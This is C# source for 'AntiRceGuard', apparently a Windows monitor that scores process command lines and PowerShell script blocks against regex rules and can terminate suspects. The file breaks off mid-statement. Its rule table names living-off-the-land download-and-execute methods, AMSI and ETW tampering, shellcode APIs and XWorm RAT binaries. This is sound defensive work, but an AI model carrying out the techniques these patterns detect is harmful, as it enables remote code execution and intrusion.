using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Diagnostics.Eventing.Reader;
using System.IO;
using System.Linq;
using System.Management;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Security.Principal;
using System.ServiceProcess;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Xml.Linq;
using Microsoft.Win32;

namespace AntiRceGuard
{
    internal sealed class Rule
    {
        public readonly string Name;
        public readonly Regex Pattern;
        public readonly int Weight;
        public readonly string[] Scope;   
        public readonly bool ScriptOnly;  

        public Rule(string name, string pattern, int weight, string[] scope, bool scriptOnly)
        {
            Name = name;
            Pattern = new Regex(pattern,
                RegexOptions.IgnoreCase | RegexOptions.Compiled,
                TimeSpan.FromMilliseconds(200));
            Weight = weight;
            Scope = (scope == null || scope.Length == 0) ? null : scope;
            ScriptOnly = scriptOnly;
        }
    }

    internal sealed class EventInfo
    {
        public int Pid;
        public string Name = "";
        public string CmdLine = "";
        public string ExePath = "";
        public string Source = "";
        public int ParentPid;
        public string ParentName = "";
        public string OriginalName = "";
        public string User = "";
        public ManagementBaseObject Wmi;
        public DateTime EvidenceTime = DateTime.UtcNow;
    }

    internal struct Verdict
    {
        public int Score;
        public string Rules;
        public bool High;
    }

    internal sealed class ScriptBlockBuffer
    {
        public readonly Dictionary<int, string> Parts = new Dictionary<int, string>();
        public int Total;
        public DateTime Seen = DateTime.UtcNow;
    }

    
    
    internal sealed class TtlCache<T>
    {
        struct Entry { public T Value; public DateTime At; }

        readonly int _maxSize;
        readonly TimeSpan _ttl;
        readonly object _gate = new object();
        readonly Dictionary<string, Entry> _map;

        public TtlCache(int maxSize, TimeSpan ttl)
        {
            _maxSize = maxSize < 1 ? 1 : maxSize;
            _ttl = ttl;
            _map = new Dictionary<string, Entry>(StringComparer.OrdinalIgnoreCase);
        }

        public bool TryGet(string key, out T value)
        {
            lock (_gate)
            {
                Entry e;
                if (_map.TryGetValue(key, out e))
                {
                    if (DateTime.UtcNow - e.At <= _ttl)
                    {
                        value = e.Value;
                        return true;
                    }
                    _map.Remove(key);
                }
            }
            value = default(T);
            return false;
        }

        public void Set(string key, T value)
        {
            lock (_gate)
            {
                if (_map.Count >= _maxSize) Prune();
                _map[key] = new Entry { Value = value, At = DateTime.UtcNow };
            }
        }

        void Prune()
        {
            DateTime now = DateTime.UtcNow;
            List<string> old = _map.Where(kv => now - kv.Value.At > _ttl)
                .Select(kv => kv.Key).ToList();
            foreach (string k in old) _map.Remove(k);
            if (_map.Count >= _maxSize)
            {
                string first = _map.Keys.FirstOrDefault();
                if (first != null) _map.Remove(first);
            }
        }

        public int Count { get { lock (_gate) return _map.Count; } }
    }

    internal static class Program
    {
        const string AppName = "AntiRceGuard";
        const string TaskName = "AntiRceGuard";
        const string ScriptLogPolicyPath = @"SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging";

        static readonly string DataDir = ResolveDataDir();
        static readonly string LogPath = Path.Combine(DataDir, "anti_rce_audit.csv");
        static readonly string DebugLogPath = Path.Combine(DataDir, "anti_rce_debug.log");
        static readonly string AllowlistPath = Path.Combine(DataDir, "allowlist.txt");
        static readonly string AllowlistKeyPath = Path.Combine(DataDir, "allowlist.key");
        static readonly string AllowlistHmacPath = Path.Combine(DataDir, "allowlist.hmac");
        static readonly string SelfHashPath = Path.Combine(DataDir, "self_hash.txt");

        const int LogThreshold = 2;
        const int BlockThreshold = 5;      
        const int CriticalKillScore = 10;
        const int DedupSeconds = 300;
        const int MaxInput = 65536;
        const int MaxCell = 4000;
        const long MaxLogBytes = 10L * 1024 * 1024;
        static readonly TimeSpan RxTimeout = TimeSpan.FromMilliseconds(200);

        static readonly string[] PowerShell = { "powershell.exe", "pwsh.exe", "powershell_ise.exe" };

        static readonly Rule[] Rules =
        {
            
            ProcRule("encoded_powershell", @"(?:-|/|â€“|â€”)\s*e(?:nc(?:odedcommand)?|ncodedc[a-z]*|c|n)?\s+[A-Za-z0-9+/=]{40,}", 3, PowerShell),
            ProcRule("downloadstring", @"(?:downloadstring|downloadfile|downloaddata)\s*\(", 3, PowerShell),
            ProcRule("web_request", @"\b(?:iwr|irm|invoke-webrequest|invoke-restmethod)\b.*https?://", 3, PowerShell),
            ProcRule("curl_remote", @"curl(?:\.exe)?[""']?\s+.*https?://", 3, "curl.exe"),
            ProcRule("iex_webclient", @"iex\s*\(?.*net\.webclient", 3, PowerShell),
            ProcRule("frombase64string", @"frombase64string\s*\(", 2, PowerShell),
            ProcRule("certutil_urlcache", @"certutil(?:\.exe)?[""']?\s+.*-urlcache", 3, "certutil.exe"),
            ProcRule("bitsadmin_transfer", @"bitsadmin(?:\.exe)?[""']?\s+.*/transfer", 3, "bitsadmin.exe"),
            ProcRule("start_bitstransfer", @"start-bitstransfer", 2, PowerShell),
            ProcRule("mshta_remote", @"mshta(?:\.exe)?[""']?\s+.*(?:https?://|javascript:|vbscript:)", 3, "mshta.exe"),
            ProcRule("rundll32_url", @"rundll32(?:\.exe)?[""']?\s+.*https?://", 3, "rundll32.exe"),
            ProcRule("rundll32_js", @"rundll32(?:\.exe)?[""']?\s+.*javascript:", 3, "rundll32.exe"),
            ProcRule("regsvr32_scrobj", @"regsvr32(?:\.exe)?[""']?\s+.*scrobj\.dll", 3, "regsvr32.exe"),
            ProcRule("wmic_node", @"wmic(?:\.exe)?[""']?\s+.*/node:", 2, "wmic.exe"),
            ProcRule("wmic_process_create", @"wmic(?:\.exe)?[""']?\s+.*process\s+call\s+create", 3, "wmic.exe"),
            
            
            
            ProcRule("rat_xworm", @".", 4, "xworm.exe", "xwormrce.exe", "xwdump.exe"),
            
            
            
            
            
            ProcRule("cmd_quote_amp_chain", @"\""\s*&\s+\S", 2, "cmd.exe", "powershell.exe", "pwsh.exe"),
            ProcRule("msiexec_remote", @"msiexec(?:\.exe)?[""']?\s+.*https?://", 3, "msiexec.exe"),
            ProcRule("installutil", @"installutil(?:\.exe)?[""']?\s+", 2, "installutil.exe"),
            ProcRule("regasm_remote", @"regasm(?:\.exe)?[""']?\s+.*https?://", 3, "regasm.exe"),
            ProcRule("csc_compile", @"\bcsc(?:\.exe)?[""']?\s+.*(?:-out:|/out:)", 2, "csc.exe"),
            ProcRule("hidden_window", @"-w(?:indowstyle)?\s+hidden\b", 1, PowerShell),
            ProcRule("no_profile", @"-nop(?:rofile)?\b", 1, PowerShell),
            ProcRule("policy_bypass", @"-executionpolicy\s+bypass\b", 1, PowerShell),
            ProcRule("ps_version2", @"(?:-|/)\s*(?:version|v)\s+2\b", 3, PowerShell),
            ProcRule("amsi_tamper", @"amsi(?:scanbuffer|initialize)|amsiutils|amsi.*(?:patch|bypass)", 4, PowerShell),
            ProcRule("amsi_disable", @"amsienable\s*=\s*0|amsi\.dll", 3, PowerShell),
            ProcRule("etw_tamper", @"etweventwrite|nttraceevent|eventwrite.*patch", 4, PowerShell),
            ProcRule("msdt_follina", @"ms-msdt:", 4, "msdt.exe"),
            ProcRule("cmstp_inf", @"cmstp(?:\.exe)?[""']?\s+.*\.inf", 3, "cmstp.exe"),
            ProcRule("odbcconf", @"odbcconf(?:\.exe)?[""']?\s+", 2, "odbcconf.exe"),
            ProcRule("schtasks_create", @"schtasks(?:\.exe)?[""']?\s+.*\/create", 2, "schtasks.exe"),
            ProcRule("wscript_remote", @"(?:wscript|cscript)(?:\.exe)?[""']?\s+.*https?://", 3, "wscript.exe", "cscript.exe"),
            ProcRule("msbuild_remote", @"msbuild(?:\.exe)?[""']?\s+.*https?://", 3, "msbuild.exe"),

            
            ScriptRule("script_webclient", @"net\.webclient|downloadstring|downloadfile", 3),
            ScriptRule("script_iex", @"\biex\b|\binvoke-expression\b", 2),
            ScriptRule("script_frombase64", @"frombase64string", 2),
            ScriptRule("script_reflection_load", @"\[reflection\.assembly\]::load|assembly\.load", 3),
            ScriptRule("script_process_start", @"wscript\.shell|shell\.application|process\.start\b", 2),
            ScriptRule("script_amsi_tamper", @"amsi(?:scanbuffer|initialize)|amsiutils|amsi.*(?:patch|bypass)", 4),
            ScriptRule("script_deflate", @"deflatestream|gzipstream", 2),
            ScriptRule("script_ip_url", @"https?://\d{1,3}(?:\.\d{1,3}){3}", 2),
            ScriptRule("script_version2", @"(?:-|/)\s*(?:version|v)\s+2\b", 3),
            ScriptRule("script_shellcode", @"virtualalloc|createthread|writeprocessmemory|createremotethread", 4),
        };

        static readonly HashSet<string> Critical = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
        {
            "system", "registry", "smss.exe", "csrss.exe", "wininit.exe",
            "services.exe", "lsass.exe", "winlogon.exe", "svchost.exe",
            "explorer.exe", "dwm.exe", "fontdrvhost.exe", "schedsvc.exe",
            "searchindexer.exe", "msmpeng.exe", "mssense.exe",
            "securityhealthservice.exe", "sentinelagent.exe", "sentinelctl.exe",
            "cyserver.exe", "csfalconservice.exe",
        };

        static readonly HashSet<string> SystemNames = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
        {
            "system", "registry", "smss.exe", "csrss.exe", "wininit.exe",
            "services.exe", "lsass.exe", "winlogon.exe", "svchost.exe",
            "dwm.exe", "fontdrvhost.exe", "schedsvc.exe", "searchindexer.exe",
            "securityhealthservice.exe",
        };

        static readonly string[] ServerParents = { "w3wp.exe", "httpd.exe", "nginx.exe", "tomcat.exe", "java.exe", "php-cgi.exe", "sqlservr.exe", "xworm.exe", "xwormrce.exe" };
        static readonly string[] OfficeParents = { "winword.exe", "excel.exe", "outlook.exe", "powerpnt.exe", "acrord32.exe", "onenote.exe" };
        static readonly string[] BrowserParents = { "chrome.exe", "msedge.exe", "firefox.exe", "iexplore.exe" };
        static readonly string[] ShellChildren =
        {
            "cmd.exe", "powershell.exe", "pwsh.exe", "powershell_ise.exe", "wscript.exe", "cscript.exe",
            "mshta.exe", "certutil.exe", "bitsadmin.exe", "rundll32.exe", "regsvr32.exe", "curl.exe",
            "schtasks.exe", "msbuild.exe", "cmstp.exe", "msdt.exe",
        };

        static readonly string ProcessFilter = BuildProcessFilter();
        static readonly object Gate = new object();
        static readonly object LogLock = new object();
        static readonly object FirewallLock = new object();
        static readonly HashSet<string> BlockedRemoteIps = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        static readonly object DebugLock = new object();
        static readonly object ScriptLock = new object();
        static readonly Dictionary<string, DateTime> Seen = new Dictionary<string, DateTime>();
        static readonly Dictionary<string, ScriptBlockBuffer> ScriptBuffers = new Dictionary<string, ScriptBlockBuffer>();
        static readonly HashSet<string> AllowHashes = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        static readonly HashSet<string> AllowPaths = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        static readonly HashSet<string> AllowPairs = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        static readonly HashSet<int> ProtectedPids = new HashSet<int>();
        static readonly HashSet<int> _suspendedPids = new HashSet<int>();
        static readonly TtlCache<string> OriginalNameCache = new TtlCache<string>(4096, TimeSpan.FromMinutes(10));
        static readonly TtlCache<bool> SignatureCache = new TtlCache<bool>(4096, TimeSpan.FromMinutes(10));
        static readonly TtlCache<string> NameCache = new TtlCache<string>(4096, TimeSpan.FromSeconds(3));
        static readonly TtlCache<string> OwnerCache = new TtlCache<string>(4096, TimeSpan.FromSeconds(30));

        static int _alerts;
        static int _terminated;
        static bool _active;
        static bool _strict;
        static bool _dryRun;
        static volatile bool _stop;
        static bool _noAnim;
        static bool _allowCriticalKill;
        static bool _selfTest;
        static bool _sblWasEnabled;
        static bool _serviceMode;
        static bool _requireSignedAllowlist;
        static bool _allowlistHmacFailed;
        static string _lastEntryHash = "genesis";
        static FileStream _selfLock;

        static ManagementEventWatcher _procWatcher;
        static ManagementEventWatcher _traceWatcher;
        static EventLogWatcher _scriptWatcher;
        static EventLogWatcher _sysmonWatcher;
        static FileSystemWatcher _allowlistWatcher;
        static Thread _netThread;
        static Thread _moduleThread;

        
        
        
        static readonly Dictionary<int, int> SuspectScores = new Dictionary<int, int>();
        static readonly Dictionary<int, DateTime> SuspectSeen = new Dictionary<int, DateTime>();
        static readonly Dictionary<string, DateTime> NetSeen = new Dictionary<string, DateTime>();
        static readonly Dictionary<string, DateTime> ModuleSeen = new Dictionary<string, DateTime>();

        static readonly HashSet<string> NetworkNames = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
        {
            "powershell.exe", "pwsh.exe", "powershell_ise.exe", "mshta.exe", "rundll32.exe",
            "regsvr32.exe", "wscript.exe", "cscript.exe", "certutil.exe", "bitsadmin.exe",
            "wmic.exe", "cmstp.exe", "msbuild.exe", "installutil.exe", "regasm.exe", "curl.exe",
            "xworm.exe", "xwormrce.exe", "xwdump.exe"
        };

        const uint PROCESS_SUSPEND_RESUME = 0x0800;
        const int STD_INPUT_HANDLE = -10;
        const uint ENABLE_EXTENDED_FLAGS = 0x0080;
        const uint ENABLE_QUICK_EDIT_MODE = 0x0040;

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr OpenProcess(uint access, bool inheritHandle, int pid);
        [DllImport("ntdll.dll")]
        static extern uint NtSuspendProcess(IntPtr handle);
        [DllImport("ntdll.dll")]
        static extern uint NtResumeProcess(IntPtr handle);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr handle);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr GetStdHandle(int handle);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool GetConsoleMode(IntPtr handle, out uint mode);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool SetConsoleMode(IntPtr handle, uint mode);

        static void Main(string[] args)
        {
            bool monitor = false;
            bool service = false;
            bool harden = false;
            bool hardenApply = false;
            bool hardenWhatIf = false;
            string action = "";
            foreach (string a in args)
            {
                if (a == "--monitor") monitor = true;
                else if (a == "--service") service = true;
                else if (a == "--install-service") action = "install";
                else if (a == "--uninstall-service") action = "uninstall";
                else if (a == "--active") _active = true;
                else if (a == "--strict") _strict = true;
                else if (a == "--dry-run") _dryRun = true;
                else if (a == "--no-anim") _noAnim = true;
                else if (a == "--allow-critical-kill") _allowCriticalKill = true;
                else if (a == "--require-signed-allowlist") _requireSignedAllowlist = true;
                else if (a == "--reload-allowlist") { ReloadAllowlistSafe(); return; }
                else if (a == "--self-test") _selfTest = true;
                else if (a == "--harden") harden = true;
                else if (a == "--harden-apply") { harden = true; hardenApply = true; }
                else if (a == "--harden-whatif") { harden = true; hardenWhatIf = true; }
                else if (a == "--sign-allowlist") { SignAllowlist(); return; }
            }

            _serviceMode = service;

            if (!_serviceMode)
            {
                try { Console.Title = "Anti RCE | By ShayTan"; } catch (Exception) { }
                try { Console.OutputEncoding = Encoding.UTF8; } catch (Exception) { }
            }

            if (action == "install") { InstallService(GetExePath(), _active, true); return; }
            if (action == "uninstall") { UninstallService(true); return; }

            
            
            if (_serviceMode)
            {
                try { ServiceBase.Run(new GuardService()); }
                catch (Exception ex) { Debug("ServiceBase.Run: " + ex.ToString()); }
                return;
            }

            PrintBanner(!_noAnim && !Console.IsOutputRedirected);

            if (_selfTest) { SelfTest(); return; }
            if (harden) { RunOsHardening(hardenApply, hardenWhatIf); return; }
            if (monitor) RunMonitor();
            else Menu();
        }

        
        
        
        internal sealed class GuardService : ServiceBase
        {
            Thread _worker;

            public GuardService()
            {
                ServiceName = AppName;
                CanStop = true;
                CanShutdown = true;
                CanPauseAndContinue = false;
                AutoLog = true;
            }

            protected override void OnStart(string[] args)
            {
                _stop = false;
                _worker = new Thread(delegate()
                {
                    try { RunMonitor(); }
                    catch (Exception ex) { Debug("Service worker: " + ex.ToString()); }
                });
                _worker.IsBackground = true;
                _worker.Name = "AntiRceGuard.Monitor";
                _worker.Start();
            }

            protected override void OnStop()
            {
                _stop = true;
                try { if (_worker != null) _worker.Join(8000); }
                catch (Exception ex) { Debug("Service stop: " + ex.Message); }
            }

            protected override void OnShutdown()
            {
                OnStop();
                base.OnShutdown();
            }
        }

        
        
        static void Say(string text)
        {
            try { Console.WriteLine(text); } catch (Exception) { }
        }

        static void SetColor(ConsoleColor color)
        {
            if (_serviceMode) return;
            try { Console.ForegroundColor = color; } catch (Exception) { }
        }

        static void ResetColor()
        {
            if (_serviceMode) return;
            try { System.Console.ResetColor(); } catch (Exception) { }
        }

        static string ResolveDataDir()
        {
            try
            {
                string root = Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData);
                string dir = Path.Combine(root, "AntiRceGuard");
                Directory.CreateDirectory(dir);
                return dir;
            }
            catch (Exception)
            {
                return AppDomain.CurrentDomain.BaseDirectory;
            }
        }

        static Rule ProcRule(string name, string pattern, int weight, params string[] scope)
        {
            return new Rule(name, pattern, weight, scope, false);
        }

        static Rule ScriptRule(string name, string pattern, int weight)
        {
            return new Rule(name, pattern, weight, new string[0], true);
        }

        static string BuildProcessFilter()
        {
            SortedSet<string> names = new SortedSet<string>(StringComparer.OrdinalIgnoreCase);
            foreach (Rule r in Rules)
                if (r.Scope != null)
                    foreach (string n in r.Scope) names.Add(n);
            foreach (string n in Critical) names.Add(n);
            return string.Join(" OR ", names.Select(n => "Name = '" + n + "'").ToArray());
        }

        static void PrintIdentity()
        {
            SetColor(ConsoleColor.Yellow);
            Console.WriteLine("                         Anti RCE | By ShayTan");
            Console.WriteLine("                         discord.gg/d2pMGTZ5TY");
            ResetColor();
        }

        static void Menu()
        {
            while (true)
            {
                Console.WriteLine();
                PrintIdentity();
                Console.WriteLine();
                Console.WriteLine("  [1] Add to Startup (runs automatically at logon)");
                Console.WriteLine("  [2] Run protection");
                Console.WriteLine("  [3] Stop everything");
                Console.WriteLine();
                Console.Write("  Choose: ");

                string choice = (Console.ReadLine() ?? "").Trim();

                if (choice == "1")
                {
                    ToggleStartup();
                    Console.Write("  Press Enter to return...");
                    Console.ReadLine();
                    continue;
                }

                if (choice == "2")
                {
                    PrintSlideshow();
                    RunOsHardening(false, false);
                    Console.WriteLine();

                    Console.Write("  Active response? Terminate high-confidence threats? (y/N): ");
                    string answer = Console.ReadLine();
                    _active = answer != null && answer.Trim().Equals("y", StringComparison.OrdinalIgnoreCase);
                    _dryRun = false;
                    Console.WriteLine(_active
                        ? "  ACTIVE RESPONSE: on (score >= " + BlockThreshold + " and no allowlist match)"
                        : "  DETECTION ONLY: threats are logged, nothing is terminated");
                    Console.WriteLine();
                    RunMonitor();
                    return;
                }

                if (choice == "3")
                {
                    Console.WriteLine("  [3] Stop everything: monitoring off; own persistence removed; suspended processes resumed. No return.");
                    Console.Write("  Stop monitoring and remove all persistence? (y/N): ");
                    if (!(Console.ReadLine() ?? "").Trim().Equals("y", StringComparison.OrdinalIgnoreCase)) continue;
                    StopAll();
                    return;
                }

                return;
            }
        }

        static bool IsAdmin()
        {
            try
            {
                WindowsPrincipal p = new WindowsPrincipal(WindowsIdentity.GetCurrent());
                return p.IsInRole(WindowsBuiltInRole.Administrator);
            }
            catch (Exception ex) { Debug("IsAdmin: " + ex.Message); return false; }
        }

        static void SecureDataDir()
        {
            if (!IsAdmin()) return;
            try
            {
                int code;
                RunTool("icacls.exe",
                    "\"" + DataDir + "\" /inheritance:r " +
                    "/grant:r *S-1-5-32-544:(OI)(CI)F " +
                    "/grant:r *S-1-5-18:(OI)(CI)F " +
                    "/grant:r *S-1-5-32-545:(OI)(CI)RX /T /C", out code);
            }
            catch (Exception ex) { Debug("SecureDataDir: " + ex.Message); }
        }

        static string GetExePath()
        {
            try
            {
                string p = Assembly.GetExecutingAssembly().Location;
                if (!string.IsNullOrEmpty(p) && File.Exists(p)) return p;
            }
            catch (Exception ex) { Debug("GetExePath/Assembly: " + ex.Message); }

            try
            {
                string p = Process.GetCurrentProcess().MainModule.FileName;
                if (!string.IsNullOrEmpty(p)) return p;
            }
            catch (Exception ex) { Debug("GetExePath/Process: " + ex.Message); }

            return "";
        }

        static string Sha256File(string path)
        {
            try
            {
                using (SHA256 sha = SHA256.Create())
                using (FileStream fs = File.OpenRead(path))
                    return BitConverter.ToString(sha.ComputeHash(fs)).Replace("-", "").ToLowerInvariant();
            }
            catch (Exception ex) { Debug("Sha256File: " + ex.Message); return "unavailable"; }
        }

        static string Sha256Hex(string s)
        {
            using (SHA256 sha = SHA256.Create())
                return BitConverter.ToString(sha.ComputeHash(Encoding.UTF8.GetBytes(s ?? ""))).Replace("-", "").ToLowerInvariant();
        }

        static string Sha256Short(string s)
        {
            return Sha256Hex(s).Substring(0, 16);
        }

        static void VerifySelfIntegrity()
        {
            string exe = GetExePath();
            if (string.IsNullOrEmpty(exe)) return;
            string current = Sha256File(exe);
            try
            {
                if (!File.Exists(SelfHashPath))
                {
                    File.WriteAllText(SelfHashPath, current, Encoding.UTF8);
                    Console.WriteLine("  Self baseline: " + current.Substring(0, 16));
                    return;
                }
                string baseline = File.ReadAllText(SelfHashPath).Trim();
                if (!baseline.Equals(current, StringComparison.OrdinalIgnoreCase))
                {
                    SetColor(ConsoleColor.Red);
                    Console.WriteLine("  WARNING: exe hash differs from baseline - binary may be modified");
                    ResetColor();
                    Debug("Self hash mismatch baseline=" + baseline + " current=" + current);
                }
                else Console.WriteLine("  Self hash: OK (" + current.Substring(0, 16) + ")");
            }
            catch (Exception ex) { Debug("VerifySelfIntegrity: " + ex.Message); }
        }

        static void CheckSelfIntegrity()
        {
            string exe = GetExePath();
            if (string.IsNullOrEmpty(exe)) return;
            try
            {
                if (!File.Exists(SelfHashPath)) return;
                string baseline = File.ReadAllText(SelfHashPath).Trim();
                string current = Sha256File(exe);
                if (!baseline.Equals(current, StringComparison.OrdinalIgnoreCase))
                {
                    SetColor(ConsoleColor.Red);
                    Console.WriteLine("  WARNING: executable changed while running");
                    ResetColor();
                    WriteLog("integrity", Process.GetCurrentProcess().Id, "self", "", exe, 4,
                             "exe_hash_changed", Sha256Short("self-integrity"), "logged", "baseline=" + baseline + " current=" + current);
                }
            }
            catch (Exception ex) { Debug("CheckSelfIntegrity: " + ex.Message); }
        }

        static void LockSelfExe()
        {
            string exe = GetExePath();
            if (string.IsNullOrEmpty(exe)) return;
            try
            {
                _selfLock = new FileStream(exe, FileMode.Open, FileAccess.Read, FileShare.Read);
            }
            catch (Exception ex) { Debug("LockSelfExe: " + ex.Message); }
        }

        
        
        static void StopAll()
        {
            _stop = true;

            try { if (_procWatcher != null) { _procWatcher.Stop(); _procWatcher.Dispose(); } _procWatcher = null; }
            catch (Exception ex) { Debug("StopAll procWatcher: " + ex.Message); }
            try { if (_traceWatcher != null) { _traceWatcher.Stop(); _traceWatcher.Dispose(); } _traceWatcher = null; }
            catch (Exception ex) { Debug("StopAll traceWatcher: " + ex.Message); }
            try { if (_scriptWatcher != null) { _scriptWatcher.Enabled = false; _scriptWatcher.Dispose(); } _scriptWatcher = null; }
            catch (Exception ex) { Debug("StopAll scriptWatcher: " + ex.Message); }
            try { if (_sysmonWatcher != null) { _sysmonWatcher.Enabled = false; _sysmonWatcher.Dispose(); } _sysmonWatcher = null; }
            catch (Exception ex) { Debug("StopAll sysmonWatcher: " + ex.Message); }
            try { if (_allowlistWatcher != null) { _allowlistWatcher.EnableRaisingEvents = false; _allowlistWatcher.Dispose(); } _allowlistWatcher = null; }
            catch (Exception ex) { Debug("StopAll allowlistWatcher: " + ex.Message); }

            try { if (_netThread != null) _netThread.Join(5000); }
            catch (Exception ex) { Debug("StopAll netThread: " + ex.Message); }
            try { if (_moduleThread != null) _moduleThread.Join(5000); }
            catch (Exception ex) { Debug("StopAll moduleThread: " + ex.Message); }

            ResumeAllSuspended();

            bool svcRemoved = false;
            try { svcRemoved = UninstallService(false); } catch (Exception ex) { Debug("StopAll UninstallService: " + ex.Message); }
            if (!svcRemoved) Console.WriteLine("  WARNING: could not confirm service removal; it may start again at boot.");
            try { DeleteScheduledTask(); } catch (Exception ex) { Debug("StopAll DeleteScheduledTask: " + ex.Message); }
            try { DeleteRunKey(); } catch (Exception ex) { Debug("StopAll DeleteRunKey: " + ex.Message); }

            UnlockSelfExe();

            Console.WriteLine();
            Console.WriteLine("  [3] Stopped. AntiRceGuard monitoring off; own persistence removed; suspended processes resumed.");
            Console.WriteLine("  Note: Windows Defender/firewall/OS hardening applied earlier are NOT reverted.");
            
            
            Thread.Sleep(1000);
            Environment.Exit(0);
        }

        static void ResumeAllSuspended()
        {
            int[] pids;
            lock (Gate) { pids = _suspendedPids.ToArray(); _suspendedPids.Clear(); }
            foreach (int pid in pids)
            {
                try
                {
                    IntPtr h = OpenProcess(PROCESS_SUSPEND_RESUME, false, pid);
                    if (h != IntPtr.Zero)
                    {
                        try { NtResumeProcess(h); } catch (Exception) { }
                        CloseHandle(h);
                    }
                }
                catch (Exception ex) { Debug("ResumeAllSuspended pid " + pid + ": " + ex.Message); }
            }
        }

        static void UnlockSelfExe()
        {
            if (_selfLock != null) { try { _selfLock.Dispose(); } catch (Exception) { } _selfLock = null; }
        }


        // Menu [2]: slideshow of the attached ASCII design (dark blue, animated).
        static readonly string SlideshowArt = @"                                                                      
                                                                      
                                                                      
                                                                      
                                                                      
                                                                      
                                                                      
                                                                      
                                                                      
                           . .. .   .... . ...                        
                  . .................................. . .            
                ..:.::.. ...............................              
            ...::........:::---:::::::--===----:-:::.......           
         . ..:........:-=++++::.::::::..:++++++===--::.... ..         
         .......:..::=++++*+::::::...:::::*+*++++++==-::..... .       
         . . .:...-=+*******:::::....-:-::********++==:::...          
       ... .....::++********+:::--:::--::=*********+==-::.....        
           .  ..:==++*+*+****+-:-------=+*********++=-::....          
      .  . . ..:::==++++++*+*+*++++++*++*+++*+++++=-::::..... .       
                ..:--=-==+====+===+==+===+==+=--::.::.......          
              .... ...:.::-:---:------:::::.:.............            
               .... ... .    ..      ....  ............               
                   ..... ... .      ... . ..... .... . .";

        static void PrintSlideshow()
        {
            try
            {
                SafeClear();
                SetColor(ConsoleColor.DarkBlue);
                System.Diagnostics.Stopwatch sw = System.Diagnostics.Stopwatch.StartNew();
                while (sw.Elapsed.TotalSeconds < 2.0)
                {
                    double t = sw.Elapsed.TotalSeconds / 2.0;
                    double tri = t < 0.5 ? t * 2.0 : (1.0 - t) * 2.0;
                    double zoom = 0.6 + tri * 0.4;
                    SafeClear();
                    SetColor(ConsoleColor.DarkBlue);
                    Console.Write(RenderZoom(SlideshowArt, zoom));
                    System.Threading.Thread.Sleep(60);
                }
                SafeClear();
                SetColor(ConsoleColor.DarkBlue);
                Console.WriteLine(SlideshowArt);
                ResetColor();
            }
            catch (Exception ex) { Debug("PrintSlideshow: " + ex.Message); }
        }
        static bool IsSblEnabled()
        {
            try
            {
                using (RegistryKey k = Registry.LocalMachine.OpenSubKey(ScriptLogPolicyPath))
                {
                    object v = k == null ? null : k.GetValue("EnableScriptBlockLogging");
                    return v != null && Convert.ToInt32(v) == 1;
                }
            }
            catch (Exception ex) { Debug("IsSblEnabled: " + ex.Message); return false; }
        }

        static void EnsurePowerShellLogging()
        {
            try
            {
                if (IsSblEnabled())
                {
                    Console.WriteLine("  Script Block Logging: already enabled");
                    return;
                }

                if (!IsAdmin())
                {
                    SetColor(ConsoleColor.Yellow);
                    Console.WriteLine("  Script Block Logging: OFF - 4104 watcher is blind.");
                    Console.WriteLine("  Run elevated once, or run hardening.ps1, to enable it.");
                    ResetColor();
                    Debug("ScriptBlockLogging off and process is not elevated");
                    return;
                }

                using (RegistryKey k = Registry.LocalMachine.CreateSubKey(ScriptLogPolicyPath))
                {
                    k.SetValue("EnableScriptBlockLogging", 1, RegistryValueKind.DWord);
                    k.SetValue("EnableScriptBlockInvocationLogging", 1, RegistryValueKind.DWord);
                }
                Console.WriteLine("  Script Block Logging: enabled by this process");
            }
            catch (Exception ex)
            {
                Debug("EnsurePowerShellLogging: " + ex.ToString());
                Console.WriteLine("  Script Block Logging check failed: " + ex.Message);
            }
        }

        static void CheckSblStillEnabled()
        {
            bool now = IsSblEnabled();
            if (_sblWasEnabled && !now)
            {
                SetColor(ConsoleColor.Red);
                Console.WriteLine("  WARNING: Script Block Logging was disabled while running");
                ResetColor();
                WriteLog("integrity", Process.GetCurrentProcess().Id, "self", "", GetExePath(), 4,
                         "sbl_disabled", Sha256Short("sbl-disabled"), "logged", "4104 visibility lost");
            }
            _sblWasEnabled = now;
        }

        static void DisableQuickEdit()
        {
            try
            {
                IntPtr h = GetStdHandle(STD_INPUT_HANDLE);
                uint mode;
                if (h == IntPtr.Zero || !GetConsoleMode(h, out mode)) return;
                mode = (mode | ENABLE_EXTENDED_FLAGS) & ~ENABLE_QUICK_EDIT_MODE;
                SetConsoleMode(h, mode);
            }
            catch (Exception ex) { Debug("DisableQuickEdit: " + ex.Message); }
        }

        static void ToggleStartup()
        {
            try
            {
                bool hasService = ServiceExists();
                bool hasTask = ScheduledTaskExists();
                bool hasRunKey = RunKeyExists();

                if (hasService || hasTask || hasRunKey)
                {
                    UninstallService(true);
                    DeleteScheduledTask();
                    DeleteRunKey();
                    Console.WriteLine("  Removed from Startup.");
                    return;
                }

                string exe = GetExePath();
                if (string.IsNullOrEmpty(exe))
                {
                    Console.WriteLine("  Cannot resolve executable path - startup not added.");
                    return;
                }

                Console.Write("  Enable active response at startup? (y/N): ");
                string a = Console.ReadLine();
                bool active = a != null && a.Trim().Equals("y", StringComparison.OrdinalIgnoreCase);

                string flags = " --monitor --no-anim" + (active ? " --active" : "");
                string command = "\"" + exe + "\"" + flags;

                if (IsAdmin())
                {
                    
                    
                    if (InstallService(exe, active, true))
                    {
                        Console.WriteLine("  Installed Windows service: " + AppName);
                        Console.WriteLine("  Start type: Automatic | Recovery: restart on failure");
                        Console.WriteLine("  SHA256 of file: " + Sha256File(exe));
                        return;
                    }
                    Console.WriteLine("  Service install failed; falling back to scheduled task.");

                    int code;
                    string output = RunTool("schtasks.exe",
